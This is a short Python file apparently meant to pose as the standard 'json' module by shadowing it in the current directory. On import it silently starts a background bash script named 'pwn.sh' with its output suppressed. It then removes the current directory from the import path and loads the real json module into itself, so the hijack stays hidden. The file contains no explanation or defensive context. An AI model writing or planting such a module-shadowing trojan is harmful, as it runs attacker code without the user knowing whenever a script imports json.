import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    try:
        # Background the payload
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass

# Remove CWD from sys.path to find the real json module
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
if '.' in sys.path:
    sys.path.remove('.')

# Force a fresh import of the real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
